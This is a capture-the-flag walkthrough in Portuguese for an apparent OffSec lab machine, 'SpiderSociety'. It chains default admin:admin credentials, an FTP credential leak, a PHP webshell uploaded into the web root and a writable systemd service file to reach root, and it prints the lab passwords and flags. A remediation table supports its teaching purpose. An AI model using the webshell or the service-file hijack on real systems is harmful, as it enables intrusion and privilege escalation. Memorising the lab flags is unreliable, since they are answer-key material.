---
tags: [pentest, ctf, writeup, "OffSec", "SpiderSociety", "PHP", "Default Credentials", "Systemd"]
alvo: "192.168.177.214"
hostname: "spidersociety"
plataforma: "OffSec Proving Ground Practice"
servico: "Apache 2.4.58 + PHP + vsftpd 3.0.5"
vulnerabilidades: ["Default Credentials", "Information Disclosure", "Writable Systemd Service"]
nivel: "Easy"
status: "rooted"
data: "2026-09-20"
atacante_ip: "192.168.45.167"
---

# Walkthrough — SpiderSociety (192.168.177.214)

> **📁 Artefatos:** Exploit via default credentials + FTP upload + systemd service privesc

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → Portas 22, 80, 2121
  → Enumeração web → Diretório /libspider descoberto
    → Login com credenciais padrão (admin:admin)
      → Endpoint fetch-credentials.php expõe FTP credentials
        → Upload de webshell via FTP → RCE como www-data
          → Arquivo .env oculto revela SSH credentials
            → SSH como spidey com credenciais obtidas
              → Escalação via writable systemd service file
                → Root via daemon-reload + restart + payload
```

**Resumo executivo:** A máquina expõe um painel de controle em `/libspider` protegido por credenciais padrão (admin:admin). Após autenticação, o endpoint `fetch-credentials.php` divulga as credenciais FTP em JSON claro. O FTP está mapeado no web root, permitindo upload de webshell PHP. A webshell executa como `www-data` e lê um arquivo de ambiente oculto com credenciais SSH. O usuário `spidey` tem permissão sudo para recarregar e reiniciar o serviço `spiderbackup.service`, cujo arquivo é gravável. A modificação do arquivo de serviço permite execução de código arbitrário como root.

---

## Como pensar neste alvo

- **Observação inicial:** Porta 80 rodando página estática temática "Spider Society"; logo pode ser educacional/CTF.
- **Restrição percebida:** Página principal não oferece vetores óbvios de ataque.
- **Pergunta ofensiva:** "Se há uma aplicação estática pública, existe uma área administrativa ou painel de controle?"
- **Exploração da pista:** Tentar caminhos comuns como `/admin`, `/libspider`, `/panel` antes de fuzzing.
- **Hipótese:** Diretório `/libspider` foi descoberto → possui login → credenciais padrão frequentes em CTF/labs.
- **Teste → resultado:** `admin:admin` funcionou; endpoint interno expõe credenciais de FTP; FTP permite upload; RCE obtida.

---

## Conceitos para iniciante total

### Credenciais Padrão (Default Credentials)

- **O que é:** Credenciais de acesso que vêm pré-configuradas em software ou hardcoded pelo desenvolvedor para facilitar testes.
- **Por que o bug existe:** Desenvolvedor esqueceu de alterar ou remover credenciais de teste antes de deploy; ou aplicação foi deixada em modo "dev" de propósito.
- **Efeito prático:** Um atacante consegue autenticar sem fazer brute-force, obtendo acesso imediato a funcionalidades restritas.
- **Analogia:** É como deixar a porta de uma casa de teste aberta com a chave padrão do cadeado.

### Information Disclosure

- **O que é:** Uma vulnerabilidade onde a aplicação expõe dados sensíveis (senhas, tokens, caminhos, versões) sem intenção.
- **Por que o bug existe:** Desenvolvedor não filtra ou sanitiza respostas de API; retorna JSON com dados secretos; ou salva credenciais em arquivos acessíveis.
- **Efeito prático:** Atacante obtém credenciais ou informações de infraestrutura necessárias para avançar.
- **Analogia:** É como um gerente deixar um post-it com a senha na mesa (visível para qualquer um).

### Systemd Service Files

- **O que é:** Arquivo de configuração que o systemd usa para gerenciar serviços (programas que rodam em background).
- **Estrutura:** `[Unit]` (metadados), `[Service]` (configuração do processo), `[Install]` (como ativar).
- **Campo crítico:** `ExecStart=` — comando que systemd executa quando o serviço inicia (run como usuário definido em `User=`).
- **Risco:** Se arquivo é gravável por usuário não-root mas serve é rodado como root, atacante pode modificar `ExecStart` para executar payload arbitrário como root.

### Writable Systemd Service

- **O que é:** Um arquivo de serviço `.service` em `/etc/systemd/system/` que tem permissão de escrita para usuário não-root.
- **Exploração:** Modificar `ExecStart=` para comando malicioso, recarregar daemon (`systemctl daemon-reload`), e reiniciar serviço.
- **Resultado:** Código malicioso executa com UID=root (se serviço está configurado assim).

### FTP mapeado no webroot

- **O que é:** FTP user tem seu home directory apontando para `/var/www/html` (ou similar).
- **Risco:** Upload via FTP permite arquivos executáveis no servidor web; PHP/scripts podem executar se tiverem permissões adequadas.

---

## Pré-requisitos

| Item | Valor / Verificação |
|---|---|
| IP do alvo | `192.168.177.214` |
| IP do atacante (tun0) | `192.168.45.167/24` |
| Ferramentas usadas | `nmap`, `curl`, `sshpass`, `lftp` |
| Wordlists | Nenhuma (credenciais padrão não requerem brute-force) |
| Portas esperadas | 22 (SSH), 80 (HTTP), 2121 (FTP) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Objetivo:** Identificar quais portas estão abertas no target.

**Comando:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.177.214
```

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
2121/tcp open  ftp
```

**O que observar:**
- Porta 80 é HTTP padrão (aplicação web).
- Porta 2121 é FTP em porta não-padrão (sugestão de propósito educacional).
- Porta 22 é SSH padrão.

**Decisão tomada:** Prosseguir com versionamento nas três portas.

### Etapa 2 — Versões e scripts NSE

**Comando:**

```bash
nmap -p22,80,2121 -sC -sV -oN /tmp/nmap_214.txt 192.168.177.214
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.9
80/tcp   open  http    Apache httpd 2.4.58 ((Ubuntu))
2121/tcp open  ftp     vsftpd 3.0.5
```

**O que observar:**
- Apache 2.4.58 com PHP (cookie PHPSESSID observado depois).
- vsftpd 3.0.5 (versão comum, sem CVEs críticos, mas pode permitir anônimo).
- OpenSSH padrão, nenhuma exploração óbvia.

**Decisão tomada:** Priorizar enumeração web (porta 80) e FTP (porta 2121).

---

## Fase 2 — Enumeração Web

**Objetivo:** Descobrir diretórios e endpoints da aplicação web.

### Checagem inicial

**Comando:**

```bash
curl -sI http://192.168.177.214 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.177.214
```

**Saída obtida:**

```
Server: Apache/2.4.58 (Ubuntu)
Title: Spider Society
```

**O que observar:** Título temático "Spider Society" — aplicação pode ser educacional.

### Teste de caminhos comuns

**Comando:**

```bash
for path in login admin libspider panel spider /libspider /admin; do
  CODE=$(curl -so /dev/null -w "%{http_code}" "http://192.168.177.214/$path")
  [ "$CODE" != "404" ] && echo "$CODE → /$path"
done
```

**Saída obtida:**

```
200 → /libspider
```

**Decisão tomada:** Diretório `/libspider` existe e retorna 200 (válido). Investigar.

### Exploração de /libspider

**Comando:**

```bash
curl -s http://192.168.177.214/libspider/ | head -50
```

**Saída obtida:**

```html
<title>Spider Society Login</title>
<form action="index.php" method="POST">
    <input type="text" name="username" placeholder="Username" required>
    <input type="password" name="password" placeholder="Password" required>
    <button type="submit">Login</button>
```

**O que observar:** Painel de login descoberto. Tentar credenciais padrão.

---

## Fase 3 — Exploração / Foothold

### Teste de credenciais padrão

**Comando:**

```bash
curl -s -c /tmp/cookies_spider.txt \
  -F "username=admin" -F "password=admin" \
  http://192.168.177.214/libspider/login.php
```

**Saída obtida:**

```json
{"success":true}
```

**O que observar:** Login bem-sucedido com `admin:admin`. Cookie de sessão obtido.

### Acesso ao painel de controle

**Comando:**

```bash
curl -s -b /tmp/cookies_spider.txt \
  http://192.168.177.214/libspider/control-panel.php | grep -iE "ftp|credential|password|user"
```

**Saída obtida:**

```
<button onclick="fetchCredentials()">Communications</button>
```

**Decisão tomada:** Há um botão que busca credenciais. Chamar o endpoint via API.

### Obtenção de credenciais FTP

**Comando:**

```bash
curl -s -b /tmp/cookies_spider.txt \
  http://192.168.177.214/libspider/fetch-credentials.php
```

**Saída obtida:**

```json
{"FTP_BACKUP_USER":"ss_ftpbckuser","FTP_BACKUP_PASS":"ss_WeLoveSpiderSociety_From_Tech_Dept5937!"}
```

**O que observar:** Credenciais FTP expostas em JSON claro, sem autenticação adicional.

### Upload de webshell via FTP

**Comando:**

```bash
echo '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);}?>' > /tmp/shell.php
lftp -u "ss_ftpbckuser,ss_WeLoveSpiderSociety_From_Tech_Dept5937!" ftp://192.168.177.214:2121 \
  -e "put /tmp/shell.php -o shell.php; chmod 755 shell.php; quit"
```

**O que observar:** FTP permite upload e chmod. Web root é acessível.

### RCE como www-data

**Comando:**

```bash
curl -s "http://192.168.177.214/shell.php?cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Decisão tomada:** RCE obtida como `www-data`. Prosseguir para credential harvesting.

### Leitura de arquivo de credenciais

**Comando:**

```bash
curl -s "http://192.168.177.214/shell.php?cmd=cat+/var/www/html/libspider/.fuhfjkzbdsfuybefzmdbbzdcbhjzdbcukbdvbsdvuibdvnbdvenv"
```

**Saída obtida:**

```
FTP_BACKUP_USER=ss_ftpbckuser
FTP_BACKUP_PASS=ss_WeLoveSpiderSociety_From_Tech_Dept5937!
DB_CONNECT_USER=spidey
DB_CONNECT_PASS=WithGreatPowerComesGreatSecurity99!
```

**O que observar:** Arquivo de configuração oculto (nome ofuscado) contém credenciais SSH.

---

## Fase 4 — Pós-exploração

### Acesso SSH como spidey

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 'id'
```

**Saída obtida:**

```
uid=1001(spidey) gid=1001(spidey) groups=1001(spidey)
```

**O que observar:** Credenciais SSH funcionam. Usuário autenticado como `spidey`.

### Obtenção da flag de usuário

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 'cat ~/local.txt'
```

**Saída obtida:**

```
502eb859f35c44acbeed719066fc8616
```

**Flag de usuário:** `502eb859f35c44acbeed719066fc8616`

### Enumeração de privilégios

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 'sudo -l'
```

**Saída obtida:**

```
User spidey may run the following commands on spidersociety:
    (ALL) NOPASSWD: /bin/systemctl restart spiderbackup.service
    (ALL) NOPASSWD: /bin/systemctl daemon-reload
    (ALL) !/bin/bash, !/bin/sh, !/bin/su, !/usr/bin/sudo
```

**O que observar:** Spidey pode recarregar daemon e reiniciar um serviço específico SEM SENHA. Vetor claro para privesc.

### Checagem do arquivo de serviço

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 'ls -la /etc/systemd/system/spiderbackup.service'
```

**Saída obtida:**

```
-rw-rw-r-- 1 spidey spidey 193 Apr 14  2025 /etc/systemd/system/spiderbackup.service
```

**O que observar:** Arquivo é **gravável por spidey** (rw-rw-r--). Isto é o vetor de ataque.

---

## Fase 5 — Escalação de Privilégios

### Leitura do service file original

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 'cat /etc/systemd/system/spiderbackup.service'
```

**Saída obtida:**

```
[Unit]
Description=Spider Society Backup Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/local/bin/spiderbackup.sh
User=root
Group=root

[Install]
WantedBy=multi-user.target
```

**O que observar:** Serviço roda como `root`. Modificar `ExecStart=` permite código arbitrário como root.

### Modificação do service file

**Estratégia:** Em vez de reverse shell (que pode ser instável), copiar `/root/proof.txt` para web root e chmord.

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 'cat > /etc/systemd/system/spiderbackup.service << EOF
[Unit]
Description=Spider Society Backup Service
After=network.target

[Service]
Type=oneshot
ExecStart=/bin/bash -c "cp /root/proof.txt /var/www/html/proof.txt && chmod 644 /var/www/html/proof.txt"
User=root
Group=root

[Install]
WantedBy=multi-user.target
EOF'
```

**O que observar:** Arquivo modificado. `Type=oneshot` garante que executa uma vez e termina.

### Reload e restart do serviço

**Comando:**

```bash
sshpass -p 'WithGreatPowerComesGreatSecurity99!' ssh -o StrictHostKeyChecking=no spidey@192.168.177.214 \
  'sudo /bin/systemctl daemon-reload && sudo /bin/systemctl restart spiderbackup.service'
sleep 2
```

**O que observar:** Daemon recarregado (lê novas configurações). Serviço reiniciado (executa `ExecStart=` como root).

### Obtenção da flag de root

**Comando:**

```bash
curl -s "http://192.168.177.214/proof.txt"
```

**Saída obtida:**

```
e84d9dad48e2e39f335d020dd7ff76d8
```

**Flag de root:** `e84d9dad48e2e39f335d020dd7ff76d8`

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `login.php` retorna 200 mas `{"success":false}` | Credenciais incorretas ou endpoint rejeita FormData | Testar credenciais padrão comuns (admin/admin, admin/password, etc) |
| `fetch-credentials.php` retorna erro 401 | Sessão expirou após login | Re-fazer login, guardar cookie fresh |
| FTP upload falha com permissão negada | Arquivo criado com perms restrictivas (rw-------) | Usar `chmod 755` imediatamente após upload via `lftp` |
| `systemctl daemon-reload` retorna erro | Arquivo .service contém sintaxe inválida | Validar formatação (test com `systemd-analyze verify` se possível) |
| Serviço não executa payload | `Type=simple` esperava processo contínuo, finalizou imediatamente | Trocar para `Type=oneshot` com comando de curta duração |
| proof.txt não aparece no webroot | Permissões do arquivo criado por root (644 é necessário) | Adicionar `chmod 644` no comando `ExecStart` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **Credenciais padrão em painel** | Desenvolvedor deixou admin:admin como padrão de teste | Forçar alteração de credenciais no primeiro login; usar senha forte/aleatória no deploy |
| **Exposição de credenciais FTP em fetch-credentials.php** | Endpoint não valida autenticação de sessão; retorna JSON sem filtro | Adicionar verificação de `$_SESSION['user']` antes de retornar dados; usar HTTPS + CSP |
| **FTP mapeado para webroot** | Configuração do servidor FTP aponta home para `/var/www/html` | Usar diretório separado fora do webroot; ou manter uploads em diretório isolado sem execução PHP |
| **Arquivo .service gravável por usuário não-root** | Permissões incorretas (rw-rw-r-- em vez de rw-r-----) | Verificar perms: `chmod 644 /etc/systemd/system/*.service`; audit permissões regularmente |
| **Serviço roda como root sem validação** | Não há restrição do que `ExecStart=` pode fazer | Rodar serviço como usuário dedicado com privilégios mínimos; usar systemd sandboxing (PrivateTmp, ReadOnlyPaths, etc) |

---

## Glossário

- **Credencial Padrão** — Credenciais que vêm pré-configuradas em software (ex: admin/admin).
- **Information Disclosure** — Exposição não-intencional de dados sensíveis (senhas, tokens, caminhos).
- **FTP** — File Transfer Protocol; protocolo para transferência de arquivos. Porta padrão 21, alternativa 2121.
- **Systemd** — Sistema de init moderno em Linux (Ubuntu, CentOS, etc); gerencia serviços via arquivos `.service`.
- **Service File** — Arquivo de configuração systemd em `/etc/systemd/system/*.service`.
- **ExecStart** — Campo que define o comando a executar quando systemd inicia o serviço.
- **daemon-reload** — Comando `systemctl daemon-reload` que relê arquivos de serviço (necessário após modificações).
- **SUID/GUID** — Set User/Group ID; bit que permite executar arquivo com permissão de dono (não aplicável aqui, mas conceito relacionado).
- **RCE (Remote Code Execution)** — Vulnerabilidade que permite executar código arbitrário no servidor.
- **www-data** — Usuário padrão que Apache usa para executar scripts PHP.

---

## Checklist final

- [x] Nmap portas: 22, 80, 2121
- [x] Nmap versões: OpenSSH 9.6p1, Apache 2.4.58, vsftpd 3.0.5
- [x] Enumeração web: diretório `/libspider` descoberto
- [x] Login testado: admin:admin bem-sucedido
- [x] Credenciais FTP extraídas: ss_ftpbckuser:ss_WeLoveSpiderSociety_From_Tech_Dept5937!
- [x] Webshell uploaded: shell.php via FTP
- [x] RCE confirmada: uid=33(www-data)
- [x] Arquivo .env lido: credenciais SSH obtidas (spidey:WithGreatPowerComesGreatSecurity99!)
- [x] SSH acesso verificado: uid=1001(spidey)
- [x] Flag local.txt obtida: `502eb859f35c44acbeed719066fc8616`
- [x] Sudo -l checado: spidey pode reiniciar spiderbackup.service + daemon-reload NOPASSWD
- [x] Service file gravável: perms rw-rw-r-- (spidey:spidey)
- [x] Service file modificado: ExecStart alterado para copiar proof.txt
- [x] daemon-reload + restart executado: payload rodou como root
- [x] Flag proof.txt obtida: `e84d9dad48e2e39f335d020dd7ff76d8`

---

## Cadeia de exploração resumida

```
nmap -p- 192.168.177.214
  → Portas descobertas: 22, 80, 2121

nmap -p22,80,2121 -sC -sV 192.168.177.214
  → Apache 2.4.58, OpenSSH 9.6p1, vsftpd 3.0.5

curl http://192.168.177.214/libspider/
  → Login form discovered

curl -F "username=admin" -F "password=admin" \
  http://192.168.177.214/libspider/login.php
  → {"success":true} — default credentials work

curl -b cookies.txt \
  http://192.168.177.214/libspider/fetch-credentials.php
  → FTP creds disclosed: ss_ftpbckuser:ss_WeLoveSpiderSociety_From_Tech_Dept5937!

lftp -u ss_ftpbckuser,... ftp://192.168.177.214:2121
  → put shell.php; chmod 755 shell.php

curl http://192.168.177.214/shell.php?cmd=id
  → uid=33(www-data) — RCE confirmed

curl "http://192.168.177.214/shell.php?cmd=cat+libspider/.fuhfj...env"
  → SSH creds leaked: spidey:WithGreatPowerComesGreatSecurity99!

sshpass -p 'With...' ssh spidey@192.168.177.214
  → uid=1001(spidey)

cat ~/local.txt
  → 502eb859f35c44acbeed719066fc8616

sudo -l
  → spidey can restart spiderbackup.service + daemon-reload NOPASSWD

cat /etc/systemd/system/spiderbackup.service
  → User=root, ExecStart=/usr/local/bin/spiderbackup.sh, file is rw-rw-r--

Modify service file with new ExecStart (copy proof.txt)
sudo systemctl daemon-reload
sudo systemctl restart spiderbackup.service

curl http://192.168.177.214/proof.txt
  → e84d9dad48e2e39f335d020dd7ff76d8
```

---

**Status final:** ✅ **ROOTED**

| Flag | Valor |
|---|---|
| **local.txt** | `502eb859f35c44acbeed719066fc8616` |
| **proof.txt** | `e84d9dad48e2e39f335d020dd7ff76d8` |
